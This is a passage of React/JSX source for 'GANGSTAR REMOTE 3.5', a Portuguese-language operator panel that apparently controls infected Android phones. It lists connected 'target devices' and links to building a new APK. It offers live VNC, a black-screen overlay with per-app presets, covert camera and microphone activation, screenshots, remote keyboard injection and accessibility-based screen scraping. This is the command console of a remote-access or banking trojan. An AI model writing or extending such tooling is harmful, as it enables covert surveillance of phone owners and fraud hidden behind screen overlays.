                    <span className="absolute left-3 top-3 px-3 py-1 rounded-full bg-[#8a8a8a]/80 text-white text-[11px] font-semibold flex items-center gap-1.5">
                      <span className="w-2 h-2 rounded-full border border-white" /> 0 tasks completed
                    </span>
                    <div className="w-[150px] h-10 rounded-[8px] bg-[#e7e9ec] border border-[#dfe2e6]" />
                    <div className="absolute right-8 bottom-4 w-10 h-10 rounded-full bg-[#4ade80]/70" />
                  </div>
                  <div className="flex-1 flex flex-col px-2 pt-2">
                    <h3 className="text-[15px] leading-5 font-semibold mb-0.5">Optimize your store in Argentina</h3>
                    <p className="text-[13px] leading-[20px] text-[#616161]">Get set up to sell with step-by-step guidance, customized for your region.</p>
                    <div className="mt-auto pt-4 pb-2">
                      <button
                        type="button"
                        onClick={() => navigate('/settings')}
                        className="h-9 px-4 rounded-full border border-[#d4d4d4] bg-white text-[13px] font-medium hover:bg-[#fafafa] transition-colors"
                      >
                        Get started
                      </button>
                    </div>
                  </div>
                </div>
              </li>
            </ul>
          </div>

          {/* Identidade da página — a navbar compartilhada é a mesma do painel */}
          <div className="flex items-center gap-3 mb-4">
            <div>
              <div className="flex items-center gap-2.5">
                <h1 className="text-base font-black tracking-wide bg-gradient-to-r from-cyan-300 via-sky-400 to-blue-500 bg-clip-text text-transparent font-sans uppercase drop-shadow-[0_0_12px_rgba(0,240,255,0.7)]">
                  GANGSTAR REMOTE 3.5
                </h1>
                <span className="text-xs font-bold text-cyan-400/90 ml-1">/ VISÃO GERAL</span>
              </div>
              <p className="text-[10px] text-slate-400 font-mono uppercase tracking-widest">MONITORAMENTO DE DISPOSITIVOS EM TEMPO REAL</p>
            </div>
          </div>

          {/* Elementos que saíram da navbar de cima: no fluxo do conteúdo, abaixo
              do MONITORAMENTO, acima dos cards/estado vazio. Mesmas props e
              mesmo alinhamento à direita de antes. */}
          <div className="mb-4">
            <PanelControls
              online={onlineCount}
              offline={offlineCount}
              onRefresh={fetchDevices}
              hideIps={hideIps}
              onToggleIps={() => {
                const next = !hideIps;
                setHideIps(next);
                localStorage.setItem('hide_ips', String(next));
              }}
            />
          </div>
          {loading ? (
            <div className="h-64 flex flex-col items-center justify-center gap-3 text-slate-400">
              <div className="animate-spin rounded-full h-10 w-10 border-b-2 border-cyan-400"></div>
              <span className="text-xs font-mono text-cyan-300">Carregando VNC Ao Vivo...</span>
            </div>
          ) : devices.length === 0 ? (
            <div className="bg-[#060a17]/80 border border-cyan-500/20 rounded-2xl p-12 flex flex-col items-center justify-center text-center shadow-xl">
              <Smartphone className="w-12 h-12 text-slate-600 mb-3" />
              <h3 className="text-base font-bold text-slate-300 mb-1">Nenhum aparelho conectado no momento</h3>
              <p className="text-xs text-slate-500 max-w-sm mb-4">
                Gere um novo APK no painel para iniciar transmissões VNC em tempo real.
              </p>
              <button
                onClick={() => navigate('/build-apk')}
                className="px-5 py-2.5 bg-gradient-to-r from-cyan-500 to-blue-600 text-black font-black text-xs rounded-xl hover:from-cyan-400 hover:to-blue-500 transition-all shadow-lg shadow-cyan-500/20"
              >
                Criar Novo APK
              </button>
            </div>
          ) : (
            <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 xl:grid-cols-4 gap-4">
              {devices.map((device, index) => {
                const mockBadges = [12, 15, 5, 22, 17, 13, 11, 14];
                const badgeCount = mockBadges[index % mockBadges.length];

                return (
                  <DeviceMiniCard
                    key={device.device_id}
                    device={device}
                    badgeCount={badgeCount}
                    hideIps={hideIps}
                    onNavigateToControl={(id) => navigate(`/device/${id}`)}
                    onOpenQuickVNC={(dev) => setSelectedQuickVNCDevice(dev)}
                    onOpenModal={(type, dev) => setSelectedDeviceModal({ type, device: dev })}
                  />
                );
              })}
            </div>
          )}
        </main>

        {/* REFLEXO DA NAVBAR: tira do chão universal (espelho da tira fina do topo) */}
        <PanelFloorStrip />
      </div>

      {/* QUICK VNC MODAL (Ao Clicar em VISUALIZAR) */}
      {selectedQuickVNCDevice && (
        <QuickVNCModal
          devices={[mapDeviceToCliente(selectedQuickVNCDevice)]}
          onClose={() => setSelectedQuickVNCDevice(null)}
          onRemoveDevice={() => setSelectedQuickVNCDevice(null)}
          onNavigateToDevice={(deviceId) => {
            setSelectedQuickVNCDevice(null);
            navigate(`/device/${deviceId}`);
          }}
        />
      )}

      {/* MODAL INTERATIVO DE SELEÇÃO DE TELA PRETA & OUTRAS AÇÕES */}
      {selectedDeviceModal && (
        <div className="fixed inset-0 bg-black/80 backdrop-blur-md z-50 flex items-center justify-center p-4">
          <div className="bg-[#070b18] border border-cyan-500/40 rounded-2xl p-5 w-full max-w-lg text-slate-100 shadow-[0_0_40px_rgba(0,240,255,0.25)] max-h-[90vh] flex flex-col justify-between">
            <div className="flex items-center justify-between border-b border-slate-800 pb-3 mb-3 flex-shrink-0">
              <div className="flex items-center gap-2">
                <span className="w-2.5 h-2.5 rounded-full bg-cyan-400 shadow-[0_0_8px_#00f0ff]" />
                <h3 className="text-sm font-bold text-cyan-300 uppercase font-mono">
                  {selectedDeviceModal.type === 'blackscreen' && '⬛ SELECIONAR E ATIVAR TELA PRETA / OVERLAY'}
                  {selectedDeviceModal.type === 'camera' && '📷 Controle de Câmera Ao Vivo'}
                  {selectedDeviceModal.type === 'mic' && '🎙️ Microfone e Gravação de Áudio'}
                  {selectedDeviceModal.type === 'screenshot' && '⚡ Captura de Tela Recente'}
                  {selectedDeviceModal.type === 'leitor' && '📄 Leitor de Tela Acessibilidade V2'}
                  {selectedDeviceModal.type === 'teclado' && '⌨️ Injeção de Teclado Remoto'}
                </h3>
              </div>
              <button
                onClick={() => setSelectedDeviceModal(null)}
                className="text-slate-400 hover:text-white p-1 rounded-lg hover:bg-slate-800"
              >
                <X className="w-5 h-5" />
              </button>
            </div>

            <div className="space-y-4 overflow-y-auto flex-1 pr-1 custom-scrollbar">
              <p className="text-xs text-slate-400 font-mono">
                Dispositivo Alvo: <span className="text-cyan-300 font-bold">{selectedDeviceModal.device.custom_name || selectedDeviceModal.device.model || selectedDeviceModal.device.device_id}</span>
              </p>

              {modalStatus && (
                <div className="p-2.5 bg-cyan-500/15 border border-cyan-500/40 rounded-xl text-cyan-300 text-xs font-mono text-center shadow-lg">
                  {modalStatus}
                </div>
              )}

              {/* SELEÇÃO E ATIVAÇÃO DE TELA PRETA CUSTOM & PRESETS */}
              {selectedDeviceModal.type === 'blackscreen' && (
                <div className="space-y-3">
                  <div className="flex items-center justify-between bg-slate-900 border border-slate-800 p-2.5 rounded-xl">
                    <span className="text-xs text-slate-300 font-bold">Estado Atual:</span>
                    <button
                      onClick={handleDisableBlackScreen}
                      className="px-3 py-1 bg-red-500/20 border border-red-500/50 hover:bg-red-500 hover:text-white text-red-300 font-bold text-xs rounded-lg transition-all"
                    >
                      Desativar Tela Preta
                    </button>
                  </div>

                  <label className="text-xs font-bold text-slate-300 block">Selecione o Preset de Tela Preta / Overlay:</label>
                  
                  <div className="grid grid-cols-1 gap-2 max-h-64 overflow-y-auto pr-1">
                    {BLACK_SCREEN_PRESETS.map((preset) => (
                      <button
                        key={preset.id}
                        onClick={() => handleApplyBlackScreenPreset(preset)}
                        className="flex items-center justify-between p-3 bg-slate-900/80 hover:bg-cyan-500/20 border border-slate-800 hover:border-cyan-500/50 rounded-xl text-xs font-bold text-slate-200 transition-all text-left group"
                      >
                        <div className="flex items-center gap-2.5">
                          <span className="text-base">{preset.icon}</span>
                          <div>
                            <p className="group-hover:text-cyan-300 transition-colors">{preset.name}</p>
                            {preset.package_name && (
                              <p className="text-[9px] text-slate-500 font-mono">{preset.package_name}</p>
                            )}
                          </div>
                        </div>
                        <span className="px-2 py-1 bg-cyan-500/20 border border-cyan-500/40 rounded text-[9px] text-cyan-300 font-mono group-hover:bg-cyan-400 group-hover:text-black transition-all">
                          ATIVAR
                        </span>
                      </button>
                    ))}
                  </div>
                </div>
              )}

              {selectedDeviceModal.type === 'camera' && (
                <div className="space-y-3">
                  <div className="grid grid-cols-2 gap-2">
                    <button
                      onClick={() => handleSendModalCommand('OPEN_CAMERA_FRONT')}
                      className="p-3 bg-slate-900 border border-cyan-500/30 rounded-xl hover:bg-cyan-500/20 hover:text-cyan-300 text-xs font-bold text-slate-200 transition-all flex flex-col items-center gap-1.5"
                    >
                      <Camera className="w-5 h-5 text-cyan-400" />
                      <span>Câmera Frontal</span>
                    </button>
                    <button
                      onClick={() => handleSendModalCommand('OPEN_CAMERA_BACK')}
                      className="p-3 bg-slate-900 border border-cyan-500/30 rounded-xl hover:bg-cyan-500/20 hover:text-cyan-300 text-xs font-bold text-slate-200 transition-all flex flex-col items-center gap-1.5"
                    >
                      <Camera className="w-5 h-5 text-cyan-400" />
                      <span>Câmera Traseira</span>
                    </button>
                  </div>
                </div>
              )}

              {selectedDeviceModal.type === 'mic' && (
                <div className="space-y-3">
                  <div className="grid grid-cols-2 gap-2">
                    <button
                      onClick={() => handleSendModalCommand('START_MIC')}
                      className="p-3 bg-slate-900 border border-cyan-500/30 rounded-xl hover:bg-cyan-500/20 hover:text-cyan-300 text-xs font-bold text-slate-200 transition-all flex flex-col items-center gap-1.5"
                    >
                      <Mic className="w-5 h-5 text-emerald-400" />
                      <span>Iniciar Microfone</span>
                    </button>
                    <button
                      onClick={() => handleSendModalCommand('STOP_MIC')}
                      className="p-3 bg-slate-900 border border-slate-800 rounded-xl hover:bg-red-500/20 hover:text-red-300 text-xs font-bold text-slate-200 transition-all flex flex-col items-center gap-1.5"
                    >
                      <Mic className="w-5 h-5 text-red-400" />
                      <span>Parar Gravador</span>
                    </button>
                  </div>
                </div>
              )}

              {selectedDeviceModal.type === 'teclado' && (
                <div className="space-y-3">
                  <label className="text-xs text-slate-300 font-bold block">Texto a injetar no celular:</label>
                  <input
                    type="text"
                    value={modalTextContent}
                    onChange={(e) => setModalTextContent(e.target.value)}
                    placeholder="Digite a mensagem ou comando..."
                    className="w-full bg-slate-950 border border-cyan-500/40 rounded-xl p-2.5 text-xs text-slate-100 focus:outline-none focus:border-cyan-400"
                  />
                  <div className="flex justify-end gap-2">
                    <button
                      onClick={() => {
                        handleSendModalCommand('TYPE', { text: modalTextContent });
                        setModalTextContent('');
                      }}
                      className="px-4 py-2 bg-gradient-to-r from-cyan-500 to-blue-500 text-black font-bold text-xs rounded-xl hover:from-cyan-400 hover:to-blue-400 transition-all flex items-center gap-1"
                    >
                      <Send className="w-3.5 h-3.5" />
                      Injetar Texto
                    </button>
                  </div>
                </div>
              )}

              {selectedDeviceModal.type === 'leitor' && (
                <div className="space-y-3">
                  <p className="text-xs text-slate-400">
                    O Leitor V2 permite extrair a árvore de componentes da tela atual do aparelho em tempo real.
                  </p>
                  <button
                    onClick={() => handleSendModalCommand('REQUEST_HIERARCHY')}
                    className="w-full py-2.5 bg-slate-900 border border-cyan-500/40 rounded-xl text-cyan-300 font-bold text-xs hover:bg-cyan-500/20 transition-all flex items-center justify-center gap-1.5"
                  >
                    <FileText className="w-4 h-4" />
                    Capturar Estrutura da Tela
                  </button>
                </div>
              )}

              {selectedDeviceModal.type === 'screenshot' && (
                <div className="space-y-3">
                  <p className="text-xs text-slate-400">
                    Captura instantânea de tela requisitada ao aparelho.
                  </p>
                  <button
                    onClick={() => handleSendModalCommand('TAKE_SCREENSHOT')}
                    className="w-full py-2 bg-gradient-to-r from-cyan-500 to-blue-500 text-black font-bold text-xs rounded-xl hover:from-cyan-400 hover:to-blue-400 transition-all"
                  >
                    Tirar Nova Foto da Tela
                  </button>
                </div>
              )}
            </div>
          </div>
        </div>
      )}
    </div>
  );
}
